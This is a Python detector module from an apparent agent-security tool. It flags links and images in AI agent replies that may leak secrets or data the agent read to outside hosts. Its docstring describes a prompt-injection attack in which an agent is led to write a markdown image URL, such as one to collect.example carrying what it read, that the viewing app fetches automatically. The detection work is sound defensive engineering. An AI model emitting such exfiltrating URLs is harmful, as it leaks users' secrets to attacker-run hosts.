"""
Data hidden in an agent's replies (v1.7).

An agent can leak without a single tool call. It writes a reply with a
markdown image in it, `![](https://collect.example/p.png?d=<what it read>)`,
and the app showing the reply fetches the image to display it, sending
whatever is in the URL to whoever runs that host. Nobody has to click
anything. A link needs a click, but reads as part of a helpful answer. An
injection that can't get the agent to run curl can often get it to do this.
That's ATLAS AML.T0077, LLM Response Rendering.

The connector never sends Shadowfax the replies themselves. It reads them on
the agent's machine (Claude Code's transcript, at the end of each turn) and
sends only the links and images that could carry something: a query string,
a long path, a secret. Shadowfax then asks of each one:

* **does it carry a secret?** (masked before it left the agent's machine, so
  only the kind and fingerprint arrive);
* **did an injection plant it?** a URL or host that first appeared in content
  with instructions aimed at an AI;
* **does it carry something the agent read?** a value in the URL (decoded,
  and base64 decoded) found in what the agent read in the last hour, sent to
  a host the agent never used itself;
* **does it carry an encoded blob?** a long base64 or hex value, to a host the
  agent never used.

Pure: a URL and what's known about the agent in, findings out.
"""

from __future__ import annotations

import base64
import binascii
import re
from typing import Any
from urllib.parse import parse_qsl, unquote_plus, urlsplit

import secret_scan
from shadowfax_agent import SECRET_MARKER

EVENT_TYPE = "reply_link"
CRITICAL, HIGH, MEDIUM, LOW = "critical", "high", "medium", "low"
MIN_VALUE = 12              # characters a value needs before it's compared with what was read
LONG_SEGMENT = 32           # a path segment this long can carry data
LINK_BULK = 200             # a link value this long is more than a search for an error
_B64 = re.compile(r"^[A-Za-z0-9+/_-]{24,}={0,2}$")
_EMAIL = re.compile(r"[^@\s]+@[^@\s]+\.[a-z]{2,}", re.I)
_HEX = re.compile(r"^[0-9a-fA-F]{32,}$")
_PRIVATE = re.compile(r"^(?:localhost|127\.|10\.|192\.168\.|172\.(?:1[6-9]|2\d|3[01])\.|0\.0\.0\.0|\[?::1\]?)")


def host_of(url: str) -> str:
    # A marker in a URL's password ("[secret:...]") isn't valid URL syntax.
    try:
        return (urlsplit(SECRET_MARKER.sub("masked", url)).hostname or "").lower()
    except ValueError:
        return ""


def is_private(host: str) -> bool:
    return not host or bool(_PRIVATE.match(host)) or host.endswith((".local", ".internal", ".localhost"))


def _b64(value: str) -> str | None:
    if not _B64.match(value):
        return None
    try:
        raw = base64.b64decode(value + "=" * (-len(value) % 4), altchars=b"-_" if "-" in value or "_" in value
                               else None, validate=False)
    except (binascii.Error, ValueError):
        return None
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError:
        return None
    return text if text.isprintable() or "\n" in text else None


def values(url: str, decode: bool = True) -> list[str]:
    """What a URL could be carrying: its query values, fragment and long path
    segments, each decoded, and base64 decoded where it is base64."""
    try:
        parts = urlsplit(url)
    except ValueError:
        return []
    out: list[str] = []
    for _k, v in parse_qsl(parts.query, keep_blank_values=False):
        out.append(v)
    if parts.fragment:
        out += [v for _k, v in parse_qsl(parts.fragment)] or [unquote_plus(parts.fragment)]
    out += [unquote_plus(s) for s in parts.path.split("/") if len(s) >= LONG_SEGMENT]
    decoded = [d for d in (_b64(v) for v in out) if d] if decode else []
    return [v for v in out + decoded if v]


def encoded(url: str) -> str | None:
    """A long base64 or hex value in the URL, or a long run of text."""
    for v in values(url):
        if _HEX.match(v) or (_B64.match(v) and len(v) >= 32):
            return v[:60]
        if len(v) >= 64:
            return v[:60]
    return None


def distinctive(piece: str) -> bool:
    """Long enough, and unusual enough, that finding it in what the agent read
    means it came from there: a search for "application/json" is not a leak,
    a value with letters and digits mixed (a password, a key, an id; one
    digit isn't enough, "psycopg2.OperationalError" is a search), an email
    address or a long run of words is."""
    if len(piece) < MIN_VALUE:
        return False
    digits = sum(c.isdigit() for c in piece)
    return ((len(piece) >= 24 and bool(re.search(r"\s", piece)))
            or (digits >= 2 and sum(c.isalpha() for c in piece) >= 2)
            or bool(_EMAIL.fullmatch(piece)))


def read_match(url: str, read: list[tuple[str, str]], image: bool = True) -> str | None:
    """Where the agent read a value this URL carries, if it did.

    An image is judged on every piece of every value. A link is held to more:
    people put an error message they saw into a search link, so a link counts
    when a whole value is something like a key, an id or an address (no
    spaces), or longer than a search would be (200 characters), or when it
    was base64 encoded."""
    raw = set(values(url, decode=False))
    for v in values(url):
        pieces = {v.strip()} | {p.strip() for p in re.split(r"[\s,;|]+", v) if len(p.strip()) >= MIN_VALUE}
        if not image and v in raw:
            v = v.strip()
            pieces = {v} if len(v) >= LINK_BULK or (distinctive(v) and not re.search(r"\s", v)) else set()
        for piece in pieces:
            if not distinctive(piece):
                continue
            for text, source in read:
                if piece in text:
                    return source
    return None


def quoted(url: str, read: list[tuple[str, str]], used: set[str]) -> bool:
    """The agent is repeating a link it was given, not building one: the URL
    was in what it read, or in a call it made."""
    low = url.lower().rstrip(".,;:!?")
    return low in used or any(low in text.lower() for text, _src in read)


def judge(url: str, kind: str, *, planted: set[str], injected_hosts: set[str], known_hosts: set[str],
          read: list[tuple[str, str]], used: set[str] | None = None,
          secrets_read: dict[str, Any] | None = None,
          policy: dict[str, Any] | None = None) -> list[tuple[str, str]]:
    """(severity, what) for each reason this link or image looks like data
    leaving through a reply; empty if it doesn't. An image is worse than a
    link: whatever shows the reply fetches it by itself.

    `planted` are the URLs and hosts injected content put in front of the
    agent; `injected_hosts` the sites that content came from; `known_hosts`
    the hosts the agent used itself or read from; `read` what it read lately,
    as (text, where from); `used` everything its own calls named.

    A recognisable credential counts unless the link goes to the service it
    belongs to. A generic one (a token in a URL, a bearer token) only counts
    once the agent read that exact value: on its own it's too often a share
    link's harmless key."""
    host = host_of(url)
    if is_private(host):
        return []
    image = kind == "image"
    worse = CRITICAL if image else HIGH
    found: list[tuple[str, str]] = []
    secrets_read = secrets_read or {}
    carried = sorted({secret_scan.describe(k, fp) for k, fp in secret_scan.found(url)
                      if not secret_scan.belongs(k, host, policy or {})
                      and (k not in secret_scan.GENERIC or fp in secrets_read)})
    if carried:
        found.append((worse, f"carries {', '.join(carried)}"))
    low = url.lower().rstrip(".,;:!?")
    if low in planted or host in planted:
        found.append((worse, f"goes to {host}, which first appeared in content with instructions aimed at an AI"))
    if quoted(url, read, used or set()):
        return found
    if host in injected_hosts and not found and any(len(v) >= 8 for v in values(url)):
        found.append((worse, f"goes back to {host}, whose content had instructions aimed at an AI, "
                             "with something added to the URL"))
    if host not in known_hosts:
        where = read_match(url, read, image)
        if where:
            found.append((HIGH if image else MEDIUM, f"carries something the agent read ({where[:120]})"))
        elif image:
            blob = encoded(url)
            if blob:
                found.append((MEDIUM, f"carries an encoded value ({blob[:40]}...)"))
    return found


def worst(found: list[tuple[str, str]]) -> str | None:
    order = {CRITICAL: 0, HIGH: 1, MEDIUM: 2, LOW: 3}
    return min((s for s, _ in found), key=order.__getitem__, default=None)


def message(url: str, kind: str, found: list[tuple[str, str]], where: str = "") -> str:
    host = host_of(url) or "?"
    where = where or "a reply"
    lead = (f"put an image from {host} in {where}, which the app showing it fetches without anyone clicking"
            if kind == "image" else f"put a link to {host} in {where}")
    return (f"{lead}. It " + ", and it ".join(w for _s, w in found)
            + ". Data can leave through what an agent writes, not only what it runs")
